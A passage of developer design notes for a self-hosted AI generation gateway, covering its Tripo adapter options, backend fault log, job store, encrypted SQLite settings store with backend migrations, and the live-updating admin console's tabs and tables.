`_rig_types_for` — rig model `v1.0-20240301` rigs BIPEDS only, so `options_of`
normalizes a stored `rig_type` to `biped`, `public_fields` narrows
`input_rig_type.choices` to `["biped"]`, and a client value outside the set is
REFUSED (`TripoInput` — a final content error that ends the job before the rig task
exists, never quietly bent to biped: a caller asking for a quadruped must learn the
alias cannot do it); and `generate_parts`, which Tripo
rejects together with texture/pbr/quad/smart_low_poly, so `options_of` forces those
four off and a stored alias can never build a request that comes back 400. Client
labels: `input_face_num` → `face_limit` CLAMPED to 100…the model's cap (v3.1 1.5M,
v3.0 1M, v2.5 500k, P-series 50k; 150k with `quad`), `input_texture_resolution` px →
the `standard`/`detailed`/`extreme` bucket, `input_rig_type`; `input_name`/
`input_remove_background`/`input_no_fingers` are accepted and inert, and
`input_texture_prompt`/`input_pose`/`input_height_m` are NOT advertised at all —
Tripo has no field for them, and listing them would promise what the builder never
sends. The admin `face_limit` option is validated-or-`None`, NOT clamped (same
reasoning as `meshy.opt_polycount`: a stored value out of range means the candidate
is broken, and silently rewriting an admin's number is worse than falling back).
Covered by `test_tripo.py` + `test_tripo_adapter.py` (HTTP stub).

### `faults.py`

The backend fault log (pure, stdlib only): every time a backend
FAILED, kept for the console. It exists because every such signal used to vanish by
itself — `backend_error` is popped by the next good poll, a failed-over chat call
books as a 200, a job that crashed and then succeeded on a retry is a clean `done` —
so comfyui-strix (Evo-X2) crashing five times in 20 min on 2026-09-13 showed nowhere
but the journal. **`unreachable` is NOT a fault** (`faults.NOT_FAULT_KINDS`; Kai
2026-09-14: a backend that is off is a state, not an error): `record()` drops it and
`events_since()` hides rows written before the rule, so no recording point can book it,
and `faults_info` counts no downtime for such an outage — the live status keeps saying
"unreachable". A connection lost WHILE a job runs is `connection_lost`
(`_gen_fault_kind`: a builtin `ConnectionError`/`ReadError` after connecting — the
box died mid-work), which IS a fault. `main._note_fault(backend, source, kind, detail)`
records at the
recording points: `health` in `refresh_backend` (ONCE per outage — the first poll at
which the outage is a FAULT, usually the UP→DOWN one; `backend_error[bid]
["fault_since"]` carries that moment across every later poll whatever kind it shows,
and the next UP writes kind `faults.RECOVERED` with `dur_s` = now − `fault_since`,
which is what downtime sums from; the open-outage downtime in `faults_info` reads the
same key. Keyed on the CURRENT kind instead, a timeout→unreachable outage was never
closed and an unreachable→timeout one closed without opening), `call` in `_dispatch_over` (failover exceptions,
llama-swap's 502, and any 5xx passed to the client, with the body snippet), `job` in
`_run_job` (EVERY failed attempt, self-retries included — the job row
hides those), `watchdog` in `_spawn_comfy_restart`. Always on and independent of
`stats.enabled`: a bounded memory ring plus SQLite `faults.db` (`faults.db_path`,
`retention_days` default 7, startup-only; an unopenable DB degrades to memory and the
Statistic panel says so). `bundles()` groups by backend+source+kind+status+
`bundle_key` (hex ids and numbers masked — computed ONCE at `record()` into column
`bkey`; `init()` adds and backfills it on an older DB), `per_backend()` clips downtime
to the window and counts an outage STILL open (`down_since` from `backend_error`) up
to now. `main.faults_info()` is memoised 5 s keyed on `faults.generation()` (a new
event shows at once; it runs per Dashboard tick and per /health), resolves Hosts-tab labels and feeds the Dashboard (card, a
`faults · 24h` column, panel `_dash_faults`) and Statistic (`_faults_panel`, anchor
`#faults`); `/health` carries `faults_24h` per backend. `faults.db*` is in
`.gitignore` AND both `deploy.sh` exclude lists — without the latter `rsync --delete`
wipes prod's log on every deploy. `test_faults.py`.

### `jobs.py`

Generation job store: SQLite metadata + on-disk artifacts under
`jobs/<id>/<n>.<ext>` (image/video/audio; manifest carries `kind`+`mime`),
lifecycle `queued→running→done|failed`, TTL pruning. Also persists job **inputs**
(`set_inputs`: prompt/params/reference images, each with `sha256`+`bytes` like a
result entry — the job view proves WHICH bytes ran; JSON in meta, no migration)
and `reconcile_orphans()` (startup:
mark interrupted `running`/`queued` as failed). Terminal states are FINAL: every status
writer (`set_status`, `fail`, `complete`, `complete_json`) is conditioned
on the row still being queued/running, so the first terminal write wins — a worker
finishing after a cancel can neither mark the job `done` nor resurrect it to `running`
(`set_status` returns False then, and the worker stops), and `complete()` of a row that
is no longer live writes no artifact directory. `merge_meta` is the one writer that
reaches a terminal row (facts, never status). `prune_once` removes FINISHED jobs only —
a short client `ttl_s` used to delete a running job under its worker.
`resolve_id(id, owner)` turns a short id into the full one: the /ui shows `id[:12]`,
clients copied exactly that and every /v1/jobs route answered "not found" for a job that
existed. A unique prefix of 8–31 lowercase-hex chars resolves; a full-length id passes
unchanged; anything else is never searched. Only jobs `owner` may see count (own +
`default`/NULL — `_check_owner`'s rule; `None` = admin), so a foreign job neither resolves
nor turns a prefix ambiguous: the same 404 as no match, never a 403/409 that confirms it
exists. `main._require_job_owner` is the ONE caller — it answers 409 "ambiguous job id
prefix, N matches: <ids>" (never the first match; the ids come from `jobs.prefix_ids`
under the same visibility rule, so a 409 never names another owner's job) and hands the full id to all four routes, so
the view and its result URLs carry it (`test_job_id_prefix`). The /ui job heading keeps
the short form with the full id as `title` and a `data-copy` button (`_COPY_JS`, in
`_CONFIRM_JS`: delegated, so it survives the live morph; `navigator.clipboard` only in a
secure context, else a textarea + `execCommand('copy')` — the console is plain http on
the LAN; "Copied" only when the copy really happened).
**Hand over** (`jobs.hand_over`, `admin.job_handover`, POST `/ui/job/{id}/handover`): the
admin gives a FINISHED media job to an existing user, who then fetches it via
`/v1/jobs/<id>` under their own key (the previous owner gets the 403 of any foreign job).
Only `done` + media task moves — a live job belongs to the client still polling it, a
failed one has nothing to give, chat/response rows are not media. The UPDATE never
touches `updated` (it is the run's END time: RUN_S feeds median/ETA and the speed stats)
or `created` (list order), and only EXTENDS the expiry to at least the default TTL from
now, so a job handed over shortly before its TTL is not pruned under the recipient. The
call log keeps the original caller (cost stays with whoever generated). The picker
(`_job_handover_html`) preselects the current owner and sends its field via its own
form (`form=` on the button); refusals come back as `?msg=` on the job page
(`test_job_handover`).
`test_jobs_lifecycle.py`. Carries `owner`. Reused for
**background Responses** jobs (task type `response`, result via `complete_json`).
A job's DURATION is its run time, `jobs.RUN_S` = updated − COALESCE(`started`,
created): the first `set_status(…, "running")` (the claim) stamps `started` once, a
failover re-claim keeps it. updated − created counted the time a job sat parked
behind a busy backend, so the `dur` column, the ETA median, the Media generation avg
and the scheduler's boot seed all called a backend with a long queue slow. Rows from
before the column fall back to `created`. `test_job_run_time.py`.
The schema has no execution-stage column or stage writer. `init()` removes the
obsolete `stage` column from existing databases; every row represents one alias job.

### `store.py`

Writable SQLite store, the console's source of truth: backends,
chat aliases, generation aliases (+ workflow_json/mapping/fixed), users (api keys
**encrypted** via `secret.key`, and therefore re-readable: the user editor
pre-fills an existing key so it can be copied again — masked, gated by the
`show_user_keys` setting, default ON, `admin._show_user_keys()`), IP aliases,
server settings. Seeded once from
config, then authoritative. `decrypt_secret` lets LEGACY plaintext pass through (old
rows keep working until re-saved); anything that must have been minted by the gateway
itself — the /ui session cookie — decrypts with `strict=True`, or a hand-typed value
is accepted as genuine. A BACKEND's api key is the opposite of a user key: never
rendered back (`_facet_form` shows a blank password field + an `api_key_clear` box;
blank keeps the stored key — the summary only carries `api_key_set`; the old "copy a
config backend into the store" path and its `_backend_api_key` callback went with
backends v2 phase 5a; `test_backend_key_field.py`).

**Backends v2 (`backends_v2`; phase 1 storage, phase 4 the row is the "backend").**
Backends are stored as ONE row per physical host: `{name, address, group_key, facets:
[...], <host keys>}`, each facet a VERBATIM flat backend dict (routing `name`/`type`
unchanged, `api_key` encrypted). The one-time migration groups by `backend_group_key`
= the same rule as `main.backend_host` (explicit `host` stripped, else URL hostname,
else name). A new row is named after its facets' common name, else an explicit non-IP
`host`, else the first facet's name; clashes get `-2`, `-3`, … . The flat facade
(`list/get/upsert/delete_backend`) keeps its old signatures and results.
**Membership is explicit (phase 4)**: a facet is in a row because it was PUT there.
`upsert_backend` updates an EXISTING facet in place in its row whatever `host`/URL it
now carries; a NEW facet goes into `host_row=<row>` (ValueError, nothing written, for
an unknown row), else by the legacy rule — the first row whose `group_key` equals its
`backend_group_key`, else a new row (the old console and hostctl-driven saves rely on
that; `group_key` survives on the row ONLY as this matching key). Rows persist when
empty — also when the old console deletes a host's last backend — and go only by
`delete_backend_host(name)` (the row AND its facets, dual-written to the legacy table;
returns the removed ids `type:name` for reference clean-up; refused for a managed
host's row). `create_backend_host(name, address)` (unique, non-blank; empty
`group_key`, so nothing joins it by URL), `rename_backend_host` (a managed host's row
only to its managed name), `move_facet(name, type, to_row)` (the facet dict unchanged —
its `host` FIELD, the managed-host attachment, is never touched; host keys stay with
their rows). The old console's rename (delete + upsert of the new identity) passes the
old facet's row as `host_row` (`admin.backend_save`), or a rename would regroup the
backend by its URL. `migrate_backends_v2` (run by `init`) copies
`backends` once, in one `BEGIN IMMEDIATE` transaction, guarded by the settings marker
`backends_v2_migrated` (hidden from `get_settings`); encrypted keys are copied
verbatim (nothing decrypted, so a wrong `secret.key` cannot lose one). The old table
stays as the ROLLBACK copy: while `_DUAL_WRITE_LEGACY` is on, every facade write
applies the same change to it in the same transaction, so the previous code version
finds current data — remove after acceptance. A facet whose url is stored BLANK (derived
since phase 5) goes into the legacy table with the url its row's address derives
(`_legacy_copy` → `derive_facet_url`; the old code needs a real url on every row), and
`set_backend_host_fields` with an `address` change (and `move_facet`) rewrites the
legacy copies of that row's blank-url facets; backends_v2 keeps the blank
(`test_backends_tabs_5b.LegacyCopyFillsTheDerivedUrl`). Rollback caveat: edits the OLD code makes
after a rollback are not seen by v2 when rolling forward (the marker is already set).
Host-level keys on a row (`store.HOST_FIELDS`): `max_concurrent`, `parallel_facets`,
`discovery_interval_s` (phase 3, under Concurrency/busy below), and since phase 4
`address`, `label`, the four GPU-policy flags (`store.HOST_FLAG_FIELDS` = the keys of
`scheduler.HOST_FLAGS`, absent = the default; store stays dependency-free, so
`test_backend_rows.py` pins the two lists equal) and `managed` (the `managed_hosts`
entry this row IS). `migrate_host_settings` (run by `init` after the other two, marker
`host_settings_migrated`, one transaction) copies each settings `hosts` entry onto the
row whose `group_key` equals its key (the old host string; invalid values skipped),
drops entries matching no row with ONE warning naming them, and links every managed
host (`_link_managed_row`: the first unlinked row whose `group_key` is its name gets
`managed` and is renamed to that name when free; else a new EMPTY row `{name, managed,
group_key: name}` — the group_key so a backend attached later by its `host` field joins
it by the legacy rule; a taken name gets `-2` + a warning). While `_DUAL_WRITE_LEGACY`
is on, settings `hosts` stays as the rollback copy and every write of a row's
label/flags (`set_host`, `set_backend_host_fields`, rename, row delete) re-syncs its
entry, keyed by the row's `group_key` (else name), in the same transaction; without
dual-write the migration removes it. `store.get_hosts()`/`set_host()` are a thin
facade over the rows keyed by ROW NAME (main's `hosts_meta` read and the host-delete
clean-up still use them; the old console's Hosts panel that wrote them is gone since
phase 5a); `set_host` on a name no row has creates an EMPTY row. `set_managed_host` links/creates the row on
an upsert and clears `managed` on a delete — the row and its facets stay.
`migrate_nanogpt` runs AFTER `init` (main's `load_config`, also on every hot reload),
so it reads the store rows from `backends_v2` once migrated and renames the facet there
and in the legacy table together. Discovery caches (`backend_models`/`backend_context`,
keyed `type:name`) need no migration: facets keep name and type.
**Derived facet URLs (phase 5).** `derive_facet_url(address, type)` (pure) gives a
facet's default URL from its row's `address`: a vendor type → its fixed base
(`VENDOR_URLS`: anthropic + the seven cloud kinds — it MIRRORS adapters'
`CLOUD_MODULES[k].URL` because store may not import adapters; `test_backends_console`
pins them equal), `comfyui` → `http://<address>:8188`, `openai` →
`http://<address>:8080` only for an IP or a LAN name (`.lan`/`.local`/… or no dot — a
public host has no guessable port/path), every other type (runpod, …) → "" (no
default: the url must be typed). An address with a port uses it; one holding
`/ ?#@` or a blank derives nothing. A facet stores `url: ""` when it is blank or equal
to the derived one; `main.rebuild_backends` fills it on the FRESH per-rebuild dicts
only (never written back — so an address change moves every derived URL with it), and
never for a facet attached to a managed host (its url is the tunnel end hostctl
derives). Every merged dict has a `url` key.

**config.yaml backends → store, once (`import_config_backends`).** The store is the
ONLY source of backends. `main.load_config` (after `_normalize_nanogpt_config`, so a
legacy `nanogpt_media` entry arrives under its migrated identity) hands the section to
`main._import_config_backends` → `store.import_config_backends`: one `BEGIN IMMEDIATE`
transaction writes every id (`type:name`) not in the settings list
`config_backends_imported` (hidden from `get_settings`) and not already a facet — by
the legacy grouping rule (`_upsert_backend_in`, `upsert_backend` without `host_row`),
`api_key` encrypted like any facet — and records each id, also one the store already
had (the store copy wins and is never overwritten, as in the old merge). A recorded id
is never imported again: a backend deleted in the console stays deleted on the next
start or hot reload, a config edit of an imported entry is ignored, and an entry ADDED
later is a new id → imported once (INFO line per import). Every load that still finds
a non-empty section logs ONE warning "config.yaml backends are no longer read — N are
in the console store; remove the section". `main.config_backends` is then EMPTY; it
keeps an entry only when the store is not active (the import-time `load_config` —
the lifespan's `store.init` → `load_config` → `rebuild_backends` imports before the
first discovery; a real process always has the store, its `init` failing stops the
boot), when the whole import raised (logged; every entry stays a config backend this
time, retried next load), or for an entry the store cannot hold (no name, not JSON —
logged per entry, no warning) — so nothing is ever dropped. `rebuild_backends`' merge of
`config_backends` is unchanged (the tests assign it directly). `backends:` is
optional: missing or null reads as `[]`; a non-list refuses the load (a hot reload
keeps the previous config). `gateway_info`'s per-backend `source` is always `"ui"`.
`test_config_backend_import.py`.

### `admin.py`

The `/ui` console (mounted via `admin.register(app)` +
`add_api_route`, *not* `include_router` — broken in this starlette build;
callbacks injected via `admin.bind(...)`).
Session-gated by `_ui_guard` once
locked. Tabs in `TABS`; a top tab can group child views via `SUBTABS` +
`_subnav()` (rendered outside `<main>` via `_page(subnav=…)`; `?sub=` on the
parent route, first child = default —
Playground: Chat | Media | Voice, Jobs & Calls: LLM | Media | Voice,
Aliases: Chat | Media, Input & Routing: Input | LLM models | Image models | LoRAs,
Server: Runtime | Restart | API Keys | Models. Routing → LLM/Image models never classify a
`routing_snapshot` model by its host's type: the snapshot holds LLM catalogs only, and a
composite account (NanoGPT, Venice) is a GEN type whose snapshot ids are its TEXT models
(that put them under Image models). Image models = name-matched LLM-hosted ids + the
composite accounts' image catalogs (`_catalog_image_models`); `_subnav(parent, sub, marks)` appends raw HTML
to a sub-tab's label — Server badges *Restart* `↻ restart` from every sub-tab while a
restart-only value differs from what runs, so a pending restart is never hidden).
**Server** (`_server_view`, one renderer for the page and every refused Save):
Runtime (`_SRV_RUNTIME` + the three flags), Restart (`_SRV_RESTART`, unit fields in
hours/minutes with `step="any"`, stored in seconds) and **API Keys** — every secret
the SERVER holds, each row its OWN form (`_srv_key_row`: set/not-set badge, a password
input never pre-filled, blank keeps): the master API key (`/ui/server/api-key` →
`server_api_key`, `store.set_settings({"api_key"})` + `_apply_server_settings`; no clear,
as before; a key with a space or control character, or over 1024 chars, is refused —
it could never match a header, and the Save also ends the console session; the sessions carry `admin_session_tag`, so a new key ends the old key's
sessions), one `<NAME> API token` per `hostapi.PROVIDERS` kind (`/ui/server/provider-
token` → `server_provider_token` → `main.save_provider_token`, `api_key_clear`) and the
Hugging Face token (`/ui/server/hf-token` → `server_hf_token` → `main.save_hf_token`,
`hf_token_clear`); a refusal is a 400 with the keys tab and the reason in THAT row,
never the value. `server_save` redirects to `?sub=<its tab>&saved=…` and validates
numbers with `_int_field`/`_float_field` (`_SRV_MIN`: port and health interval ≥ 1) —
"1.5"/"abc"/"-1" is a 400 with the form as typed, nothing stored; it used to become ""
(= the default) silently; a POST without a valid `_form` is a 400 (read as the Restart
form it CLEARED every restart-only override). **Models** (`_srv_models_body`, since
2026-10-01 — the operator's question was whether the LAN source is Thunder-specific; it
is not): what the model sync of EVERY managed host of every provider reads — the ONE
LAN model source (`_modelsrc_block`) and the model-sync catalog (`_catalog_editor`),
moved unchanged from the Backends tab, whose Managed host tab (phase 5b; before it the
Managed hosts section) keeps per-host things only and points here with one muted line (`_MHOST_MODELS`). Their routes STAYED under
`/ui/hosts/managed/` (`catalog`, `modelsrc-scan|pin|list|host` — bookmarks and scripts
keep working, nothing was removed); only the answers moved: `_models_msg` redirects to
`?sub=models&msg=…` (shown as a neutral hint there — a refusal like "host key not
fetched" must not get the ✓ banner), a refused catalog or share host is a 400 with
`_server_view(…, "models", catalog_refused=/modelsrc_refused=)` — that tab, as typed —
and the 405 page of a GET leads back there (`_ACTION_BACK` is checked by exact path
first). Static: every action redirects back with its answer (*List now* shows the
fresh listing). The card's checklist item `key: "lan"` and the sync table's *waiting
for LAN source* badge link to it (`_CHECK_LINKS`), and `hostctl.SRC_UNSET` says
"enter the share host under Server → Models". Every `/ui/server` link names the
sub-tab that holds its setting (`test_server_tabs.py`).
**Aliases** (`/ui/aliases`, formerly "Mapping") joins what used to be two tabs: the
alias list + editors, and the live alias→route overviews that were Input & Routing's
Chat/Media-aliases sub-tabs. With nothing picked the right column IS the overview
(`_routing_chat_body` / `_routing_gen_body` — its backend filter is a GET form, since
inline handlers never navigate), the chat editor carries that alias's live routes
(`_chat_alias_routes`), and every overview row's alias name opens its editor. Old URLs
redirect with their query intact (`mapping_legacy`: `/ui/mapping?…` → `/ui/aliases?…`;
`/ui/routing?sub=chat|gen` → `?sub=chat|media`); the ACTION routes stay under
`/ui/mapping/<action>` and redirect back to `/ui/aliases`. `test_aliases_tab.py`.
Both lists are TABLES like the Backends one (`_mapping_list_chat`: alias | targets — no
source column, only a config-only alias carries a `config` badge at its name; `_mapping_list_media`: alias | task | backends | mapping/endpoint), sortable by
their head, searched by the `#sf` input above them (`data-fk` `aliases-chat` /
`aliases-media`), NO button or form in them — a row is selected by its `a.rowlink`
(`?cedit=` / `?edit=`, the same URLs the old ✎ buttons had). Copy and Delete (the old ❐/✕)
sit in the editor's form bar (`_media_alias_btns`, `_chat_delete_btn` — a config-only
chat alias has none), still POST buttons through the page's action form, Delete
confirmed. The media list's task groups are gone: its task cell carries the row's
DEFAULT position as `data-sv` (task in `_TASK_OPTIONS` order, unknown tasks after,
then alias), so a click on "task" gives back exactly that order. Long cells are cut
with an ellipsis (full text in `title`); in a list column under 420 px (the media
editor's three columns) the long columns (`.opt`) are hidden by a container query —
still searched, they stay in the row's text. `test_console_tables.py`.
The workflow editor (the media half of Aliases) owns a pasted
ComfyUI API JSON and offers discovery-fed dropdowns.
`admin._object_info` fetches loader classes plus every mapped AND pinned class;
`_editor_object_info` and `_pinned_block` pass the shared pin slots when probing
each candidate, so non-loader enums use that backend's definitions too. The existing
`_oi_fields` parser handles old list combos, new `COMBO/options` combos and INT/FLOAT
bounds. `_value_control` renders any combo, not just `_is_model_field` model-file
lists (that predicate remains for automatic model-pin detection). Image pins keep
their placeholder control. Combo membership compares form-visible values, so saved
`"0"` and discovered `0` do not create duplicate/stale options; a genuinely missing
choice stays selected with a stale flag. `_apply_update_form` saves scalar pins and
backend overrides through `adapters._coerce`, like workflow defaults, preserving
numbers/booleans instead of storing every POST value as a string.
WHY: an unmapped Trellis sampler/pipeline/resolution pin silently became free text,
although the same node's mapped field offered choices in Playground; only loaders
and mapped nodes were fetched and only model enums rendered as selects.
`tests/test_pinned_widgets.py` guards per-backend non-loader discovery, zero/stale
numeric selections, bounds/booleans and typed save/inheritance.
Optional alias-wide authoring text (`guide` and `prompt_template`, `store.alias_guide` /
`set_alias_guide`, ≤ `GUIDE_MAX_CHARS` = 20,000 chars each) is read from the first
candidate carrying a non-empty value, written to every candidate on Save (blank pops the
key; over-long answers 400 as typed), served by `GET /v1/generations/{alias}/schema`
(with `"has_guide": true` on `/v1/models`) and shown as a closed `<details>` *Anleitung*
plus a delegated `data-prompt-template` button (`_TPL_JS` in `_CONFIRM_JS`, no inline
`<script>`) in Media and Voice Playgrounds (`tests/test_alias_guide.py`).
`adapters.tts_schema` applies an optional candidate key `tts` after its heuristics:
`clone_required` (bool, only when cloning is supported) overrides `clone.required`, and
`instruct_attributes` (`{str: [str]}`, validated by `_tts_instruct_attributes`, malformed
values ignored) is published top-level and on `controls.style`. Without the key the block is
unchanged (`tests/test_tts_schema_overrides.py`).
A CLOUD alias has no workflow at all: `_cloud_editor(kind, …)` + `cloud_update`
(POST `/ui/mapping/cloud-update`, which
REPLACED the Meshy-only `/ui/mapping/meshy-update`) render the vendor's option block
from `mod.OPTION_FIELDS` and read it back through `cloudtask.parse_options` →
`mod.options_of` — the same normalization the request builder applies, so editor and
builder cannot drift; the structural fields (alias, task, endpoint, model, deliver
formats, retries, the request-field table) stay the editor's and the
vendor supplies only the hints. The backend form's `#cloudopts` block carries
`cloud_max_wait`/`cloud_poll_interval` (named `cloud_*` because `#comfyopts` already
spends `max_wait`/`poll_interval`, and one form may carry each name only once). A
cloud facet stores NO url since backends v2 phase 5a: its vendor's base is derived
(`store.derive_facet_url`), and `backend_save` treats ANOTHER vendor's fixed base on a
vendor facet as blank — a meshy key sent to api.tripo3d.ai surfaces only as an auth
error at discovery; any other URL the operator typed is kept as an override.
The Aliases sub-tab is derived
when `?sub=` is absent (`?edit=`/`?new=` → media, else chat), so the dozens of
existing action links keep working unchanged and still land in the right tab.
The Media list groups by `task` in `_TASK_OPTIONS` order (unknown tasks trail
alphabetically, so a typo stays visible) with a per-group count; the task is the
header, so the row shows what differs WITHIN a group (backends · mapped params).
**Auto-update is one mechanism, not six** (`_LIVE_JS`): `_page(refresh=N)` marks
`<main data-live="N">` and a global poller re-fetches the SAME url and MORPHS the
response's `<main>` into the live one — nodes matched by `id`, `data-k` or `data-sk`
(`keyOf`), falling back to position+tag. An UPDATE never reloads, so scroll, sort
order, a focused filter, an open form, playing media and the model-viewer camera
survive it; a response without `data-live` stops the poller (what the meta tag's
absence used to mean). The poller also owns the header's `#gwlive` chip (outside
`<main>`, so the morph never touches it): `live · 4s`, `stale since hh:mm:ss` on a
non-2xx answer, `offline since …` when the fetch fails — timed from the last GOOD
update; hidden on a static page. Media Jobs is always live (15 s idle), sortable, and
pages with a `?before=<job id>` keyset (`jobs.recent(before=)`). The one deliberate real navigation is the escape hatch:
a re-fetch that REDIRECTS to a different path does `location.href = r.url`, which
is how an expired session lands on `/ui/login` instead of having a login form
morphed into `<main>` — do not "simplify" it away. The three live row templates
carry a key themselves — `_job_row` → `job-<job id>`, `_call_row` → `call-<call
id>`, `_dash_backends`' row → `bk-<_bid>` (`type:name`, because an LLM and a
ComfyUI backend may share a name) — because those lists are newest-first (and the
backends panel re-sorts ready→busy→off): without a key the reconciler matches
POSITIONALLY and a list that gains one row rewrites EVERY row, which is the one
thing the mechanism exists to avoid. `data-sk` counts as a key for the same reason
one level up — the dashboard renders three of its four tables conditionally, and an
unkeyed table node would be reused for a DIFFERENT logical table when a panel comes
or goes. Never touched: `<script>`, `[data-live-skip]` subtrees (the `.fbxview` /
`.bvhview` containers, which the server renders EMPTY and the client fills), focused/dirty form
controls, media with an unchanged `src`, and `<details open>`.
**The `<script>` rule cuts both ways, and the second way is the trap**: `adopt()`
drops a script it would otherwise INSERT, not just leave existing ones alone. So
markup that appears only in a LATER state of a live page arrives without its script
and silently never initialises — and `data-live` is typically gone in that same
response, so the poller stops and it cannot self-heal (measured: a finishing job's
`<model-viewer>`/`.fbxview` preview, a permanently black box until F5). Hence the
invariant every live page owes: **it must already contain every `<script>` any later
state of it can render** — hoist them (`job_detail_page`, `_playground_body`) and,
where the script must act on nodes arriving later, register the action in
`window.gwLiveHooks` (`gwFbxScan`, which also initialises `.bvhview`: a BVH motion
clip as an animated `SkeletonHelper` — the `AnimationMixer` must sit on the bone
GROUP, not the helper, or r160 binds no track and the figure stands still with only
console warnings). Both the job page and the Media Playground's result column show
it and the FBX viewer (`_is_bvh`/`_bvh_cell`, `_is_fbx`/`_fbx_cell`, texture from
`_fbx_tex_url`: the *basecolor* image result, else the first image — the generic
FBX's own texture path is dead; embedded clips with a duration > 0 play on loop with
a pause button and, for several, a picker — an FBX without one stays static), so `_playground_body` hoists `_FBX_VIEWER_JS` too —
import map before the model-viewer module, same reason as `job_detail_page`. Both key
the BVH viewer on the file EXTENSION and never draw a non-image mime as `<img>`, so
rows stored with the old fallback label still render. `test_admin_live.py` pins this, plus `data-live`
on `<main>` and that every JS constant parses — all three fail silently. "ES5" here
is a SYNTAX rule (no arrow functions, let/const, template strings, classes); later
DOM APIs (fetch, URL, `closest`, `Array.from`, `replaceChildren`) are used freely.
Post-morph hooks in `window.gwLiveHooks`: the SORT hook because the server always
renders insertion order and the morph re-imposes it (a clicked sort would be undone
every tick), the FILTER hook because rows the morph brings in FRESH carry no
`display` style and would ignore an active filter; the sort hook also `wire()`s
every sortable table, since a table the morph INSERTS mid-session never went through
the load-time binding and would otherwise ignore header clicks until a
real reload. The BACKEND TAB hook (`_TABS_JS`, `window.gwBackendTab`) is there
for the same reason: the open backend (backends v2 phase 5a, see *Backends console*
below) is a tab bar — General + one tab per facet — whose panes are all rendered and
only `display`-switched. The server renders ONE pane open, so the morph would reset the
operator's tab every tick; the choice lives in `sessionStorage` plus a module variable
(a browser refusing site data makes every read throw and a store-only version would
look dead) and the hook re-applies it, falling back to General when the open tab just
disappeared. A redirect's `?tab=` wins ONCE: the server marks `#btabs
data-tab-init="<key>"` (only for a key the bar has), the script reads it at LOAD —
never inside `apply()`, which every tick runs — stores it and strips `tab=` from the
URL by `history.replaceState`, or the live re-fetch of `location.href` would force that
tab back on every tick. `_TABS_JS` is emitted by `_page()` for EVERY view, not from the
form's own markup, because the morph never INSERTS a `<script>`.
`test_backend_form_tabs.py`. This replaced four `<meta http-equiv="refresh">` pages (Dashboard,
Media Jobs, Job detail, Backends while draining) and both hand-rolled fragment
pollers: `_PG_POLL_JS` + `/ui/playground/status/{job_id}` (the media playground's
result column — the dirty-input rule is what keeps the form editable now) and
`_VU_POLL_JS` + `/ui/playground/voice-upload-status`, whose terminating
`location.replace(…&vu=done)` reload, the `vu=done` parameter and its branch left
with it (one tick now refreshes the progress column AND the voice-library table).
`voice_upload` therefore 303-redirects to the GET view: the poller re-fetches
`location.href`, and a POST-only URL answers a GET with 405; the per-user progress
entry is CONSUMED once its terminal state has been rendered (`prog["seen"]` → popped
on the next GET), because `_voice_upload_prog` lives for the whole process and the
`vu=done` reload that used to make it moot is gone. Of the state-restore
hacks the reload needed, only `_FILTER_JS`'s focus/caret save+restore and the
`blur`+`beforeunload` listeners that saved them are gone; `_SCROLL_JS`'s `<main>`
restore STAYS, because
`<main>` is the page's scroll container (`body{overflow:hidden}` +
`main{overflow-y:auto}` — on desktop; below 800 px `_CSS`'s media query lets the
whole page scroll, stacks the columns, and `_SCROLL_JS` also tracks the document) and
that restore serves REAL navigation (F5, a nav link
back to a long list, a POST's 303), which the morph does not cover — it is merely
inert from the first tick onward. POST bodies parsed by
hand (`parse_qs`) to stay `python-multipart`-free. Markup conventions: `_field(label,
control, hint=)` ties its `<label for>` to the control (its id, else `fld-<name>` is
added — `_CTRL_TAG` finds the control with a regex that skips QUOTED attribute values
whole: it used to stop at the first `>`, and the type select's inline handler holds
`indexOf(…)>=0`, so the id landed INSIDE the handler and its `"` cut it short —
switching the backend type silently toggled nothing — and, since one page now holds
several forms posting the same names, `_scope_ids` prefixes each form's derived ids, or
every label would point at the first form's input, `test_backend_form_tabs`
`test_ids_are_unique_and_every_label_points_at_one`) and renders `hint` as its own row —
never append a hint inside the control;
colours come from the `:root` palette in `_CSS` (`var(--muted)` …), boxed pickers use
`.box`; a sortable cell whose text is not the quantity carries `data-sv` (raw value),
and `_SORT_JS`'s `num()` reads the console's units (`102 ms`, `1.2 s`, `5m`, `$`).
`_FILTER_JS` keeps the typed `#sf` text per view in sessionStorage under
`flt:`+path+query; a list whose query changes with every row click (Backends `?b=`,
Aliases `?cedit=`/`?edit=`) names a stable key in the input's `data-fk` instead, or the
search would come back empty after each click (`test_console_tables.py`).
**Backends console (backends v2 phase 5a/5b).** Left: ONE table of backend ROWS
(`_backends_table`: name + muted label | address | facets), rows keyed
`data-k="brow-<row>"`, NO button or form in it — a row is selected by a plain GET link
(`?b=<row>`) on the name that CSS stretches over the row (`a.rowlink::after`), the facet
cell carrying the same link above the stretch so its tooltips stay reachable. Each
facet is a SIGN filled in its state colour carrying the short type label (+ the facet's
name when the row has two facets of that type; `_facet_symbol`, class `ffacet <state>` =
`data-state`), its colour decided in ONE
place, `facet_state(summary)` → `ok`|`bad`|`off`|`warn` + reason: transitional states
first (draining, a power action running/starting, off/hung/held by the power control,
executor stuck, quarantined), then off = not enabled, bad = enabled but not healthy;
the tooltip holds the reason + `_facet_facts` (the old list's sub-line). A managed
host's row shows the HOST first (`_host_symbol`: a "host" sign), its colour from ONE pure
rule, `host_state(view)`: failed or undriven (`host_error`) bad, any op in flight warn
(a Start is still `off` until its create), off off, syncing/ready ok, every other
phase warn; tooltip = the phase (+ op). The table is `sortable` (name | address — an
IPv4 sorts numerically by `data-sv`, a host name by its text after every IP | facets —
`data-sv` = the row's WORST state, bad, warn, ok, off, then no facets) and `filterable`
by the `#sf` input above it (`data-fk="backends"`; the row's `data-ft` adds the facet
names a sign does not show); `_FILTER_JS` comes with every render through `_page(…,
scripts=)`, after `</main>` (a live page gains no script later). Under the table ONLY the scan panel (phase 5b:
the Managed hosts and RunPod volumes sections are gone, and with them every card
outside a backend); above it one line per managed host no row is linked to
(`mhost-unlinked-<n>`) and per RunPod volume no backend uses (`vol-unused-<n>`) —
both may bill — each opening its card alone (`?mhost=<name>`, `?vol=<name>`, live,
the form under `data-live-skip`). Right: the open backend (`_backend_detail`) — tab
bar `#btabs` with General, **Managed host** (key `managed`, when the row has
`managed`), one tab per facet (key `f:<type>:<name>`, caption = type label, plus the
routing name when the row has two of that type or it differs from the row), **Power**
LAST (key `power`, when `_power_facets` is not empty — it acts on the device under
every facet) and a `+` (`/ui/backends/facet-add`, POST; on a managed row "+ service"
offering comfyui/openai only) — each tab ITS OWN form inside a `data-live-skip` subtree,
